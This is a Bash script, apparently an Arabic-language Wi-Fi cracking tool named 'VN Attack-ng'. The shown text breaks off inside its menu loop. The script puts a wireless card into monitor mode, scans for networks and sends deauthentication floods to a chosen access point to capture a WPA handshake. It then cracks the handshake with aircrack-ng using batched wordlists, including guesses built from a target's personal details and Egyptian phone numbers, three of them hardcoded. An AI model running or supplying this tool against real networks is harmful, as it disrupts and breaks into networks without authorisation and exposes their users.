#!/bin/bash
# ====================================================
#   VN Attack-ng
#   مصمم الأداة: وليد زكريا عصمت
# ====================================================

GREEN='\033[0;32m'; BLUE='\033[0;34m'; RED='\033[0;31m'
YELLOW='\033[1;33m'; CYAN='\033[0;36m'; MAGENTA='\033[0;35m'
BOLD='\033[1m'; NC='\033[0m'

STATE_FILE="$HOME/.vn_attack_state.txt"
BATCH_SIZE=100000
MAX_BATCHES=200

if [ "$EUID" -ne 0 ]; then
    echo -e "${RED}[!] شغّل بصلاحيات المدير:${NC}"
    echo -e "${YELLOW}    sudo $0${NC}"; exit 1
fi

for t in airodump-ng airmon-ng aireplay-ng aircrack-ng crunch iwconfig; do
    command -v $t &>/dev/null || {
        echo -e "${RED}[!] $t غير مثبتة${NC}"
        echo -e "${YELLOW}    sudo apt install aircrack-ng crunch wireless-tools${NC}"
        exit 1
    }
done

[ ! -f "$STATE_FILE" ] && > "$STATE_FILE"

# ========== State ==========
get_state() { grep "^${1}=" "$STATE_FILE" 2>/dev/null | cut -d= -f2-; }
set_state() {
    local k="$1" v="$2"
    if grep -q "^${k}=" "$STATE_FILE" 2>/dev/null; then
        sed -i "s|^${k}=.*|${k}=${v}|" "$STATE_FILE"
    else
        echo "${k}=${v}" >> "$STATE_FILE"
    fi
}

increment_str() {
    local str="$1" charset="$2" len=${#2} result="" carry=1 i j pos
    for ((i=${#str}-1; i>=0; i--)); do
        local c="${str:$i:1}"
        if [ $carry -eq 0 ]; then result="${c}${result}"; continue; fi
        pos=-1
        for ((j=0; j<len; j++)); do [ "${charset:$j:1}" = "$c" ] && { pos=$j; break; }; done
        pos=$((pos + 1))
        if [ $pos -ge $len ]; then
            result="${charset:0:1}${result}"; carry=1
        else
            result="${charset:$pos:1}${result}"; carry=0
        fi
    done
    echo "$result"
}

# ========== 1) أرقام 8 خانات ==========
gen_numbers() {
    local out="$1" batch=$(get_state "numbers_batch"); batch=${batch:-0}
    local start="00000000"
    [ $batch -gt 0 ] && start=$(increment_str "$(get_state "numbers_last")" "0123456789")
    echo -e "${CYAN}[*] أرقام 8 خانات - الدفعة $((batch+1)) (بدء: $start)${NC}"
    > "$out"
    (timeout 90 crunch 8 8 0123456789 -s "$start" 2>/dev/null | head -n $BATCH_SIZE) >> "$out" || true
    [ -s "$out" ] && set_state "numbers_last" "$(tail -1 "$out")"
    set_state "numbers_batch" "$((batch + 1))"
    echo -e "${GREEN}[✓] $(wc -l < "$out") كلمة${NC}"
}

# ========== 2) أرقام 6 خانات ==========
gen_numbers6() {
    local out="$1" batch=$(get_state "numbers6_batch"); batch=${batch:-0}
    local start="000000"
    [ $batch -gt 0 ] && start=$(increment_str "$(get_state "numbers6_last")" "0123456789")
    echo -e "${CYAN}[*] أرقام 6 خانات - الدفعة $((batch+1))${NC}"
    > "$out"
    (timeout 60 crunch 6 6 0123456789 -s "$start" 2>/dev/null | head -n $BATCH_SIZE) >> "$out" || true
    [ -s "$out" ] && set_state "numbers6_last" "$(tail -1 "$out")"
    set_state "numbers6_batch" "$((batch + 1))"
    echo -e "${GREEN}[✓] $(wc -l < "$out") كلمة${NC}"
}

# ========== 3) PINs 4-6 ==========
gen_pins() {
    local out="$1" batch=$(get_state "pins_batch"); batch=${batch:-0}
    > "$out"
    echo -e "${CYAN}[*] PINs (4-6 أرقام) - الدفعة $((batch+1))${NC}"
    if [ $batch -eq 0 ]; then
        (timeout 30 seq -w 0000 9999) >> "$out"
        (timeout 60 crunch 6 6 0123456789 -s 000000 2>/dev/null | head -n $((BATCH_SIZE - 10000))) >> "$out" || true
    else
        local start=$(printf "%06d" $((batch * BATCH_SIZE)))
        (timeout 90 crunch 6 6 0123456789 -s "$start" 2>/dev/null | head -n $BATCH_SIZE) >> "$out" || true
    fi
    set_state "pins_batch" "$((batch + 1))"
    echo -e "${GREEN}[✓] $(wc -l < "$out") كلمة${NC}"
}

# ========== 4) حروف صغيرة ==========
gen_lowercase() {
    local out="$1" batch=$(get_state "lower_batch"); batch=${batch:-0}
    local start="aaaaaaaa"
    [ $batch -gt 0 ] && start=$(increment_str "$(get_state "lower_last")" "abcdefghijklmnopqrstuvwxyz")
    echo -e "${CYAN}[*] حروف صغيرة - الدفعة $((batch+1))${NC}"
    > "$out"
    (timeout 90 crunch 8 8 abcdefghijklmnopqrstuvwxyz -s "$start" 2>/dev/null | head -n $BATCH_SIZE) >> "$out" || true
    [ -s "$out" ] && set_state "lower_last" "$(tail -1 "$out")"
    set_state "lower_batch" "$((batch + 1))"
    echo -e "${GREEN}[✓] $(wc -l < "$out") كلمة${NC}"
}

# ========== 5) حروف كبيرة ==========
gen_uppercase() {
    local out="$1" batch=$(get_state "upper_batch"); batch=${batch:-0}
    local start="AAAAAAAA"
    [ $batch -gt 0 ] && start=$(increment_str "$(get_state "upper_last")" "ABCDEFGHIJKLMNOPQRSTUVWXYZ")
    echo -e "${CYAN}[*] حروف كبيرة - الدفعة $((batch+1))${NC}"
    > "$out"
    (timeout 90 crunch 8 8 ABCDEFGHIJKLMNOPQRSTUVWXYZ -s "$start" 2>/dev/null | head -n $BATCH_SIZE) >> "$out" || true
    [ -s "$out" ] && set_state "upper_last" "$(tail -1 "$out")"
    set_state "upper_batch" "$((batch + 1))"
    echo -e "${GREEN}[✓] $(wc -l < "$out") كلمة${NC}"
}

# ========== 6) حروف مختلطة الحالة ==========
gen_mixedcase() {
    local out="$1" batch=$(get_state "mixed_batch"); batch=${batch:-0}
    local charset="abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"
    local start="aaaaaaaa"
    [ $batch -gt 0 ] && start=$(increment_str "$(get_state "mixed_last")" "$charset")
    echo -e "${CYAN}[*] حروف مختلطة - الدفعة $((batch+1))${NC}"
    > "$out"
    (timeout 90 crunch 8 8 "$charset" -s "$start" 2>/dev/null | head -n $BATCH_SIZE) >> "$out" || true
    [ -s "$out" ] && set_state "mixed_last" "$(tail -1 "$out")"
    set_state "mixed_batch" "$((batch + 1))"
    echo -e "${GREEN}[✓] $(wc -l < "$out") كلمة${NC}"
}

# ========== 7) أرقام + حروف ==========
gen_alphanum() {
    local out="$1" batch=$(get_state "alphanum_batch"); batch=${batch:-0}
    local charset="0123456789abcdefghijklmnopqrstuvwxyz"
    local start="00000000"
    [ $batch -gt 0 ] && start=$(increment_str "$(get_state "alphanum_last")" "$charset")
    echo -e "${CYAN}[*] أرقام + حروف - الدفعة $((batch+1))${NC}"
    > "$out"
    (timeout 90 crunch 8 8 "$charset" -s "$start" 2>/dev/null | head -n $BATCH_SIZE) >> "$out" || true
    [ -s "$out" ] && set_state "alphanum_last" "$(tail -1 "$out")"
    set_state "alphanum_batch" "$((batch + 1))"
    echo -e "${GREEN}[✓] $(wc -l < "$out") كلمة${NC}"
}

# ========== 8) Hex ==========
gen_hex() {
    local out="$1" batch=$(get_state "hex_batch"); batch=${batch:-0}
    local start="00000000"
    [ $batch -gt 0 ] && start=$(increment_str "$(get_state "hex_last")" "0123456789abcdef")
    echo -e "${CYAN}[*] Hex - الدفعة $((batch+1))${NC}"
    > "$out"
    (timeout 90 crunch 8 8 0123456789abcdef -s "$start" 2>/dev/null | head -n $BATCH_SIZE) >> "$out" || true
    [ -s "$out" ] && set_state "hex_last" "$(tail -1 "$out")"
    set_state "hex_batch" "$((batch + 1))"
    echo -e "${GREEN}[✓] $(wc -l < "$out") كلمة${NC}"
}

# ========== 9) rockyou ==========
gen_rockyou() {
    local out="$1" batch=$(get_state "rockyou_batch"); batch=${batch:-0}
    local rockyou="/usr/share/wordlists/rockyou.txt"
    if [ ! -f "$rockyou" ]; then
        if [ -f "${rockyou}.gz" ]; then
            gunzip -c "${rockyou}.gz" > /tmp/rockyou.txt 2>/dev/null
            rockyou="/tmp/rockyou.txt"
        else
            echo -e "${RED}[!] rockyou غير موجود${NC}"; return 1
        fi
    fi
    local offset=$((batch * BATCH_SIZE))
    echo -e "${CYAN}[*] rockyou - الدفعة $((batch+1))${NC}"
    tail -n +$((offset + 1)) "$rockyou" | head -n $BATCH_SIZE > "$out"
    set_state "rockyou_batch" "$((batch + 1))"
    echo -e "${GREEN}[✓] $(wc -l < "$out") كلمة${NC}"
}

# ========== 10) ذكي ==========
gen_smart() {
    local out="$1" batch=$(get_state "smart_batch"); batch=${batch:-0}
    if [ $batch -eq 0 ]; then
        # مسح البيانات القديمة قبل طلب بيانات جديدة
        sed -i '/^smart_fn=/d; /^smart_ln=/d; /^smart_by=/d; /^smart_ss=/d; /^smart_fw=/d' "$STATE_FILE"
        echo -e "${YELLOW}أدخل المعلومات (اتركها فارغة إن لم تتوفر):${NC}"
        read -p "الاسم الأول: " FN; read -p "اسم العائلة: " LN
        read -p "سنة الميلاد: " BY; read -p "اسم الشبكة: " SS
        read -p "كلمة مفضلة: " FW
        set_state "smart_fn" "$FN"; set_state "smart_ln" "$LN"
        set_state "smart_by" "$BY"; set_state "smart_ss" "$SS"; set_state "smart_fw" "$FW"
    else
        FN=$(get_state "smart_fn"); LN=$(get_state "smart_ln")
        BY=$(get_state "smart_by"); SS=$(get_state "smart_ss"); FW=$(get_state "smart_fw")
    fi
    echo -e "${CYAN}[*] ذكي - الدفعة $((batch+1))${NC}"
    > "$out"
    local suffixes
    case $batch in
        0) suffixes=("" "123" "1234" "12345" "1" "!" "2024" "2025") ;;
        1) suffixes=("@" "#" "12" "007" "777" "111" "000" "666") ;;
        2) suffixes=("01" "02" "2023" "2022" "2021" "!!" "!!!" "$$") ;;
        3) suffixes=("_1" "_123" "2020" "2019" "999" "555" "??" "**") ;;
        4) suffixes=("0000" "123456" "654321" "abc" "xyz" "qwe" "asd" "zxc") ;;
        *) suffixes=("$batch" "${batch}!" "${batch}123" "${batch}2024" "${batch}@") ;;
    esac
    local bases=()
    [ -n "$FN" ] && bases+=("$FN" "${FN,,}" "${FN^}")
    [ -n "$LN" ] && bases+=("$LN" "${LN,,}" "${LN^}")
    [ -n "$SS" ] && bases+=("${SS// /}" "${SS,,}")
    [ -n "$FW" ] && bases+=("$FW" "${FW,,}")
    [ -n "$BY" ] && bases+=("$BY" "${BY:2:2}")
    [ -n "$FN" ] && [ -n "$LN" ] && bases+=("${FN}${LN}" "${FN,,}${LN,,}" "${FN}_${LN}" "${FN}.${LN}" "${LN}${FN}")
    for b in "${bases[@]}"; do
        for s in "${suffixes[@]}"; do
            echo "${b}${s}" >> "$out"; echo "${b^}${s}" >> "$out"
            echo "${b^^}${s}" >> "$out"; [ -n "$s" ] && echo "${s}${b}" >> "$out"
        done
    done
    sort -u "$out" | head -n $BATCH_SIZE > "${out}.tmp"; mv "${out}.tmp" "$out"
    set_state "smart_batch" "$((batch + 1))"
    echo -e "${GREEN}[✓] $(wc -l < "$out") كلمة${NC}"
}

# ========== 11) كلمات إنجليزية شائعة ==========
gen_common() {
    local out="$1" batch=$(get_state "common_batch"); batch=${batch:-0}
    echo -e "${CYAN}[*] شائعة إنجليزية - الدفعة $((batch+1))${NC}"
    > "$out"
    local words=(password admin welcome letmein dragon monkey shadow master qwerty football baseball princess sunshine freedom whatever trustno1 abc123 iloveyou admin123 password1 adminadmin root toor pass123 secret god login guest user test demo temp hello world love money power super star angel devil fire water earth computer internet flower summer winter spring autumn friend family mother father sister brother baby girl boy king queen prince princess heart life death night day morning evening today tomorrow yesterday)
    local suffixes=("" "1" "12" "123" "1234" "12345" "!" "@" "#" "2024" "2025" "2023" "01" "007")
    local prefixes=("" "my" "the" "Mr" "Dr")
    for w in "${words[@]}"; do
        for p in "${prefixes[@]}"; do
            for s in "${suffixes[@]}"; do
                echo "${p}${w}${s}" >> "$out"
                echo "${p}${w^}${s}" >> "$out"
                echo "${p}${w^^}${s}" >> "$out"
            done
        done
    done
    sort -u "$out" | head -n $BATCH_SIZE > "${out}.tmp"; mv "${out}.tmp" "$out"
    set_state "common_batch" "$((batch + 1))"
    echo -e "${GREEN}[✓] $(wc -l < "$out") كلمة${NC}"
}

# ========== 12) كلمات عربية ==========
gen_arabic() {
    local out="$1" batch=$(get_state "arabic_batch"); batch=${batch:-0}
    echo -e "${CYAN}[*] كلمات عربية - الدفعة $((batch+1))${NC}"
    > "$out"
    local words=(الله محمد مصر حبيبي حبيبتي الحب السلام نور قمر اسد ملك ملكة احمد محمود مصطفى علي عمر خالد سعيد حسن حسين ابراهيم يوسف مريم فاطمة عائشة خديجة سارة اسلام ايمان امل هدى رحمة جنة دنيا حياة سما بحر شمس نجوم سماء ورد ياسمين زهرة عسل شهد لولو جميلة حلوة روعة مبدع بطل سوبر فارس اسطورة ذكي شاطر كبير صغير)
    local start=$((batch * 1000)) end=$((start + 999))
    for w in "${words[@]}"; do
        for n in $(seq $start $end); do
            echo "${w}${n}" >> "$out"
            echo "${n}${w}" >> "$out"
        done
    done
    sort -u "$out" | head -n $BATCH_SIZE > "${out}.tmp"; mv "${out}.tmp" "$out"
    set_state "arabic_batch" "$((batch + 1))"
    echo -e "${GREEN}[✓] $(wc -l < "$out") كلمة${NC}"
}

# ========== 13) Leetspeak ==========
gen_leet() {
    local out="$1" batch=$(get_state "leet_batch"); batch=${batch:-0}
    if [ $batch -eq 0 ]; then
        # مسح الكلمة القديمة قبل طلب كلمة جديدة
        sed -i '/^leet_words=/d' "$STATE_FILE"
        read -p "أدخل الكلمة (أو قائمة بمسافات): " WI
        set_state "leet_words" "$WI"
    else
        WI=$(get_state "leet_words")
    fi
    echo -e "${CYAN}[*] Leetspeak - الدفعة $((batch+1))${NC}"
    > "$out"
    local suffixes=("" "1" "12" "123" "1234" "!" "2024" "2025" "@" "#")
    for word in $WI; do
        echo "$word" >> "$out"; echo "${word^}" >> "$out"; echo "${word^^}" >> "$out"
        for t in "a:@,4" "e:3" "i:1,!" "o:0" "s:5,$" "t:7" "l:1" "g:9" "b:8"; do
            local from="${t%%:*}" to="${t#*:}" first_to="${to%%,*}"
            echo "$word" | sed "s/${from}/${first_to}/g" >> "$out"
            echo "$word" | sed "s/${from}/${first_to}/g" | tr 'a-z' 'A-Z' >> "$out"
        done
        local leet="$word"
        leet=$(echo "$leet" | sed 's/a/@/g; s/e/3/g; s/i/1/g; s/o/0/g; s/s/5/g; s/t/7/g')
        echo "$leet" >> "$out"; echo "${leet^}" >> "$out"; echo "${leet^^}" >> "$out"
        for s in "${suffixes[@]}"; do
            echo "${leet}${s}" >> "$out"; echo "${word}${s}" >> "$out"
        done
    done
    sort -u "$out" | head -n $BATCH_SIZE > "${out}.tmp"; mv "${out}.tmp" "$out"
    set_state "leet_batch" "$((batch + 1))"
    echo -e "${GREEN}[✓] $(wc -l < "$out") كلمة${NC}"
}

# ========== 14) أرقام هواتف مصرية ==========
gen_phones() {
    local out="$1" batch=$(get_state "phones_batch"); batch=${batch:-0}
    > "$out"
    echo -e "${CYAN}[*] أرقام هواتف - الدفعة $((batch+1))${NC}"
    
    if [ $batch -eq 0 ]; then
        cat << 'EOF' >> "$out"
01112248380
01012248380
01512248380
EOF
        (timeout 90 crunch 8 8 0123456789 -s 00000000 2>/dev/null | head -n $((BATCH_SIZE - 15)) | sed 's/^/012/') >> "$out" || true
    else
        local prefix_idx=$(( (batch - 1) % 4 ))
        local batch_num=$(( (batch - 1) / 4 ))
        local prefixes=("012" "011" "010" "015")
        local prefix="${prefixes[$prefix_idx]}"
        local start=$(printf "%08d" $((batch_num * BATCH_SIZE)))
        (timeout 90 crunch 8 8 0123456789 -s "$start" 2>/dev/null | head -n $BATCH_SIZE | sed "s/^/${prefix}/") >> "$out" || true
    fi
    set_state "phones_batch" "$((batch + 1))"
    echo -e "${GREEN}[✓] $(wc -l < "$out") كلمة${NC}"
}

# ========== 15) تواريخ ==========
gen_dates() {
    local out="$1" batch=$(get_state "dates_batch"); batch=${batch:-0}
    > "$out"
    echo -e "${CYAN}[*] تواريخ - الدفعة $((batch+1))${NC}"
    
    case $batch in
        0)
            for y in $(seq 1900 2030); do echo "$y" >> "$out"; done
            for y in $(seq 1950 2030); do
                for m in 01 02 03 04 05 06 07 08 09 10 11 12; do
                    for d in 01 05 10 15 20 25 28; do
                        echo "${d}${m}${y}" >> "$out"
                    done
                done
            done
            ;;
        1)
            for y in $(seq 1950 2030); do
                for m in 01 02 03 04 05 06 07 08 09 10 11 12; do
                    for d in 01 05 10 15 20 25 28; do
                        echo "${y}${m}${d}" >> "$out"
                    done
                done
            done
            ;;
        *)
            local day_sets=("02 03 04" "06 07 08" "09 11 12" "13 14 16" "17 18 19" "21 22 23" "24 26 27" "29 30 31")
            local idx=$(( (batch - 2) % 8 ))
            local days=${day_sets[$idx]}
            for y in $(seq 1950 2030); do
                for m in 01 02 03 04 05 06 07 08 09 10 11 12; do
                    for d in $days; do
                        echo "${d}${m}${y}" >> "$out"
                        echo "${y}${m}${d}" >> "$out"
                    done
                done
            done
            ;;
    esac
    sort -u "$out" | head -n $BATCH_SIZE > "${out}.tmp"; mv "${out}.tmp" "$out"
    set_state "dates_batch" "$((batch + 1))"
    echo -e "${GREEN}[✓] $(wc -l < "$out") كلمة${NC}"
}

# ========== Router ==========
generate_by_type() {
    local type="$1" out="$2"
    case $type in
        numbers)    gen_numbers "$out" ;;
        numbers6)   gen_numbers6 "$out" ;;
        pins)       gen_pins "$out" ;;
        lowercase)  gen_lowercase "$out" ;;
        uppercase)  gen_uppercase "$out" ;;
        mixedcase)  gen_mixedcase "$out" ;;
        alphanum)   gen_alphanum "$out" ;;
        hex)        gen_hex "$out" ;;
        rockyou)    gen_rockyou "$out" ;;
        smart)      gen_smart "$out" ;;
        common)     gen_common "$out" ;;
        arabic)     gen_arabic "$out" ;;
        leet)       gen_leet "$out" ;;
        phones)     gen_phones "$out" ;;
        dates)      gen_dates "$out" ;;
        *) return 1 ;;
    esac
}

# ========== حلقة الكسر بالدفعات ==========
crack_with_batches() {
    local type="$1" capfile="$2" bssid="$3"
    local wl="/tmp/vn_words.txt"
    local attempt=1
    
    while [ $attempt -le $MAX_BATCHES ]; do
        echo -e "\n${YELLOW}════════════════════════════════════════════════════════${NC}"
        echo -e "${CYAN}${BOLD}   المحاولة $attempt - النوع: $type${NC}"
        echo -e "${YELLOW}════════════════════════════════════════════════════════${NC}"
        
        generate_by_type "$type" "$wl" || { echo -e "${RED}[!] فشل التوليد${NC}"; return 1; }
        
        local count=$(wc -l < "$wl")
        if [ "$count" -eq 0 ]; then
            echo -e "${RED}[!] لا توجد كلمات - استنفدت هذا النوع${NC}"; return 1
        fi
        
        echo -e "\n${YELLOW}[*] جاري الكسر بـ $count كلمة...${NC}"
        sleep 1
        
        local res
        res=$(aircrack-ng -p $(nproc) -w "$wl" -b "$bssid" "$capfile" 2>&1)
        
        if echo "$res" | grep -q "KEY FOUND"; then
            local key
            key=$(echo "$res" | grep "KEY FOUND" | sed 's/.*\[\(.*\)\].*/\1/')
            echo -e "\n${MAGENTA}${BOLD}════════════════════════════════════════════════════════${NC}"
            echo -e "${GREEN}${BOLD}   ✓✓✓ تم كسر كلمة المرور بنجاح! ✓✓✓${NC}"
            echo -e "${YELLOW}${BOLD}   كلمة المرور: ${GREEN}$key${NC}"
            echo -e "${GREEN}   النوع: $type | المحاولة: $attempt${NC}"
            echo -e "${CYAN}   مصمم الأداة: وليد زكريا عصمت${NC}"
            echo -e "${MAGENTA}${BOLD}════════════════════════════════════════════════════════${NC}"
            return 0
        fi
        
        echo -e "\n${RED}[✗] لم يتم العثور على الكلمة في هذه الدفعة${NC}"
        echo -e "${CYAN}الحالة المحفوظة: الدفعة القادمة ستبدأ من حيث انتهت هذه${NC}"
        
        if [ $attempt -ge $MAX_BATCHES ]; then
            echo -e "${RED}[!] وصلت للحد الأقصى${NC}"; return 1
        fi
        
        echo ""
        echo -e "${YELLOW}ماذا تريد الآن؟${NC}"
        echo "1) جرب 100 ألف كلمة أخرى (نفس النوع - مختلفة تماماً)"
        echo "2) غير النوع (نوع آخر من الكلمات)"
        echo "3) إيقاف المحاولة"
        read -p "اختيارك [1-3]: " next
        
        case $next in
            1) attempt=$((attempt + 1)) ;;
            2) return 2 ;;
            *) return 1 ;;
        esac
    done
}

# ========== الواجهة ==========
clear
echo -e "${CYAN}${BOLD}"
cat << "EOF"
 ██╗   ██╗ ███╗   ██╗     █████╗ ████████╗████████╗ █████╗  ██████╗██╗  ██╗    ███╗   ██╗ ██████╗ 
 ██║   ██║ ████╗  ██║    ██╔══██╗╚══██╔══╝╚══██╔══╝██╔══██╗██╔════╝██║ ██╔╝    ████╗  ██║██╔════╝ 
 ██║   ██║ ██╔██╗ ██║    ███████║   ██║      ██║   ███████║██║     █████╔╝     ██╔██╗ ██║██║  ███╗
 ╚██╗ ██╔╝ ██║╚██╗██║    ██╔══██║   ██║      ██║   ██╔══██║██║     ██╔═██╗     ██║╚██╗██║██║   ██║
  ╚████╔╝  ██║ ╚████║    ██║  ██║   ██║      ██║   ██║  ██║╚██████╗██║  ██╗    ██║ ╚████║╚██████╔╝
   ╚═══╝   ╚═╝  ╚═══╝    ╚═╝  ╚═╝   ╚═╝      ╚═╝   ╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝    ╚═╝  ╚═══╝ ╚═════╝ 
EOF
echo -e "${NC}"
echo -e "${MAGENTA}${BOLD}════════════════════════════════════════════════════════${NC}"
echo -e "${YELLOW}${BOLD}                   VN Attack-ng${NC}"
echo -e "${GREEN}${BOLD}            مصمم الأداة: وليد زكريا عصمت${NC}"
echo -e "${MAGENTA}${BOLD}════════════════════════════════════════════════════════${NC}"

# ========== 1. اكتشاف الواجهة ==========
echo -e "\n${YELLOW}[*] البحث عن كارت الشبكة...${NC}"
INTERFACE=$(iw dev 2>/dev/null | awk '/Interface/{print $2; exit}')
[ -z "$INTERFACE" ] && INTERFACE=$(ls /sys/class/net/ | grep -E '^wlan|^wlp|^wlo' | head -1)
[ -z "$INTERFACE" ] && { echo -e "${RED}[!] لا يوجد كارت لاسلكي${NC}"; exit 1; }
echo -e "${GREEN}[✓] الكارت: $INTERFACE${NC}"

# ========== 2. المراقبة ==========
echo -e "\n${YELLOW}[*] إيقاف الخدمات المتعارضة...${NC}"
airmon-ng check kill &>/dev/null; sleep 1
echo -e "${YELLOW}[*] تفعيل وضع المراقبة...${NC}"
airmon-ng start $INTERFACE &>/dev/null; sleep 3

MON_IF=$(iwconfig 2>/dev/null | grep -B1 "Mode:Monitor" | grep -oE '^[a-z0-9]+' | head -1)
[ -z "$MON_IF" ] && MON_IF=$(iw dev 2>/dev/null | awk '/Interface/{print $2}' | grep -iE 'mon' | head -1)
[ -z "$MON_IF" ] && MON_IF=$INTERFACE

if ! iwconfig $MON_IF 2>/dev/null | grep -q "Mode:Monitor"; then
    echo -e "${RED}[!] فشل وضع المراقبة على $MON_IF${NC}"; exit 1
fi
echo -e "${GREEN}[✓] واجهة المراقبة: $MON_IF${NC}"

# ========== 3. الفحص ==========
SCAN_TIME=12
echo -e "\n${YELLOW}[*] جاري فحص الشبكات ($SCAN_TIME ثانية)...${NC}"
rm -f /tmp/vn_scan-* 2>/dev/null

airodump-ng $MON_IF --output-format csv -w /tmp/vn_scan &>/dev/null &
SCAN_PID=$!
for i in $(seq $SCAN_TIME -1 1); do
    printf "\r${CYAN}    جاري الفحص... الوقت المتبقي: %2d ثانية${NC}" "$i"
    sleep 1; kill -0 $SCAN_PID 2>/dev/null || break
done
echo ""
kill -INT $SCAN_PID 2>/dev/null; sleep 2; kill -9 $SCAN_PID 2>/dev/null

CSV=$(ls /tmp/vn_scan-*.csv 2>/dev/null | head -1)
[ -z "$CSV" ] || [ ! -s "$CSV" ] && { echo -e "${RED}[!] لا يوجد ملف فحص${NC}"; exit 1; }
echo "" >> "$CSV"

# ========== 4. عرض الشبكات ==========
echo -e "\n${CYAN}${BOLD}════════════════════════════════════════════════════════════════════${NC}"
echo -e "${YELLOW}${BOLD}                        الشبكات المكتشفة${NC}"
echo -e "${CYAN}${BOLD}════════════════════════════════════════════════════════════════════${NC}"
printf "${BOLD}%-4s %-18s %-30s %-5s %-8s %-6s${NC}\n" "رقم" "BSSID" "اسم الشبكة" "قناة" "تشفير" "إشارة"
echo -e "${BLUE}--------------------------------------------------------------------${NC}"

declare -a BSSIDS CHANS ESSIDS
IDX=0
while IFS=$'\x1f' read -r bssid ch priv pwr essid; do
    [ -z "$bssid" ] && continue
    IDX=$((IDX+1))
    BSSIDS[$IDX]="$bssid"; CHANS[$IDX]="$ch"; ESSIDS[$IDX]="$essid"
    printf "${GREEN}%-4s${NC} %-18s %-30s %-5s %-8s %-6s\n" \
        "$IDX" "$bssid" "${essid:0:30}" "$ch" "$priv" "$pwr"
done < <(awk -F',' '
    /^[[:space:]]*BSSID/ { next }; /Station MAC/ { exit }; /^[[:space:]]*$/ { next }
    {
        bssid = $1; gsub(/^[[:space:]]+|[[:space:]]+$/, "", bssid); gsub(/\r/, "", bssid)
        if (bssid !~ /^[0-9A-Fa-f]{2}:[0-9A-Fa-f]{2}/) next
        channel = $4; gsub(/[[:space:]]/, "", channel); if (channel == "") next
        privacy = $6; gsub(/^[[:space:]]+|[[:space:]]+$/, "", privacy); gsub(/\r/, "", privacy)
        if (privacy == "") privacy = "OPEN"
        power = $9; gsub(/[[:space:]]/, "", power); gsub(/\r/, "", power)
        essid = $14; for (i = 15; i < NF; i++) essid = essid "," $i
        gsub(/^[[:space:]]+|[[:space:]]+$/, "", essid); gsub(/\r/, "", essid)
        if (essid == "" || essid == " ") essid = "(مخفي)"
        printf "%s\x1f%s\x1f%s\x1f%s\x1f%s\n", bssid, channel, privacy, power, essid
    }' "$CSV")

echo -e "${CYAN}${BOLD}════════════════════════════════════════════════════════════════════${NC}"
[ $IDX -eq 0 ] && { echo -e "${RED}[!] لا توجد شبكات${NC}"; exit 1; }
echo -e "${GREEN}[✓] تم اكتشاف $IDX شبكة${NC}"

# ========== 5. اختيار الشبكة ==========
echo ""
read -p "$(echo -e ${YELLOW}"أدخل رقم الشبكة: "${NC})" NUM
if ! [[ "$NUM" =~ ^[0-9]+$ ]] || [ "$NUM" -lt 1 ] || [ "$NUM" -gt "$IDX" ]; then
    echo -e "${RED}[!] رقم غير صالح${NC}"; exit 1
fi
TBSSID="${BSSIDS[$NUM]}"; TCH="${CHANS[$NUM]}"; TESSID="${ESSIDS[$NUM]}"
echo -e "\n${GREEN}[✓] الهدف: $TESSID${NC}"
echo -e "    BSSID: ${BOLD}$TBSSID${NC} | القناة: ${BOLD}$TCH${NC}"

# ========== 6. Handshake ==========
echo -e "\n${YELLOW}[*] جاري التقاط المصافحة...${NC}"
CAP="/tmp/vn_cap"; rm -f ${CAP}-* 2>/dev/null
airodump-ng --bssid "$TBSSID" -c "$TCH" -w "$CAP" "$MON_IF" &>/dev/null &
APID=$!; sleep 3
HS=0
for i in 1 2 3 4 5; do
    echo -e "${YELLOW}    محاولة $i/5 - Deauth...${NC}"
    aireplay-ng --deauth 10 -a "$TBSSID" "$MON_IF" &>/dev/null
    sleep 5
    CAPF=$(ls ${CAP}-*.cap 2>/dev/null | head -1)
    if [ -n "$CAPF" ] && aircrack-ng "$CAPF" 2>/dev/null | grep -qE "\([1-9] handshake"; then
        echo -e "${GREEN}[✓] تم التقاط Handshake!${NC}"; HS=1; break
    fi
done
kill -INT $APID 2>/dev/null; sleep 1; kill -9 $APID 2>/dev/null
CAPF=$(ls ${CAP}-*.cap 2>/dev/null | head -1)
[ -z "$CAPF" ] && { echo -e "${RED}[!] لا يوجد ملف${NC}"; exit 1; }
[ $HS -eq 0 ] && echo -e "${YELLOW}[!] Handshake غير مكتمل${NC}"

# ========== 7. قائمة الأنواع ==========
while true; do
    echo -e "\n${CYAN}${BOLD}════════════════════════════════════════════════════════${NC}"
    echo -e "${YELLOW}${BOLD}              اختر نوع قائمة الكلمات${NC}"
    echo -e "${CYAN}${BOLD}════════════════════════════════════════════════════════${NC}"
    echo " 1) أرقام 8 خانات (00000000 → 99999999)"
    echo " 2) أرقام 6 خانات (000000 → 999999)"
    echo " 3) PINs 4-6 أرقام"
    echo " 4) حروف صغيرة 8 (aaaaaaaa)"
    echo " 5) حروف كبيرة 8 (AAAAAAAA)"
    echo " 6) حروف مختلطة الحالة (AaBb...)"
    echo " 7) أرقام + حروف (0000aaa...)"
    echo " 8) Hex (0123456789abcdef)"
    echo " 9) rockyou.txt (كلمات مسربة)"
    echo "10) توليد ذكي (معلومات شخصية)"
    echo "11) كلمات إنجليزية شائعة"
    echo "12) كلمات عربية شائعة"
    echo "13) Leetspeak (p@ssw0rd)"
    echo "14) أرقام هواتف مصرية (012/011/010/015)"
    echo "15) تواريخ (سنوات + DDMMYYYY + YYYYMMDD)"
    echo -e "${CYAN}────────────────────────────────────────────────────────${NC}"
    echo " S) عرض حالة الدفعات"
    echo " R) إعادة تعيين كل الحالات"
    echo " X) خروج"
    echo -e "${CYAN}════════════════════════════════════════════════════════${NC}"
    read -p "اختيارك: " WC
    
    case $WC in
        1) CT="numbers"; break ;;
        2) CT="numbers6"; break ;;
        3) CT="pins"; break ;;
        4) CT="lowercase"; break ;;
        5) CT="uppercase"; break ;;
        6) CT="mixedcase"; break ;;
        7) CT="alphanum"; break ;;
        8) CT="hex"; break ;;
        9) CT="rockyou"; break ;;
        10) sed -i '/^smart_/d' "$STATE_FILE"; CT="smart"; break ;;
        11) CT="common"; break ;;
        12) CT="arabic"; break ;;
        13) sed -i '/^leet_/d' "$STATE_FILE"; CT="leet"; break ;;
        14) CT="phones"; break ;;
        15) CT="dates"; break ;;
        S|s)
            echo -e "\n${CYAN}--- حالة الدفعات ---${NC}"
            for t in numbers numbers6 pins lowercase uppercase mixedcase alphanum hex rockyou smart common arabic leet phones dates; do
                b=$(get_state "${t}_batch")
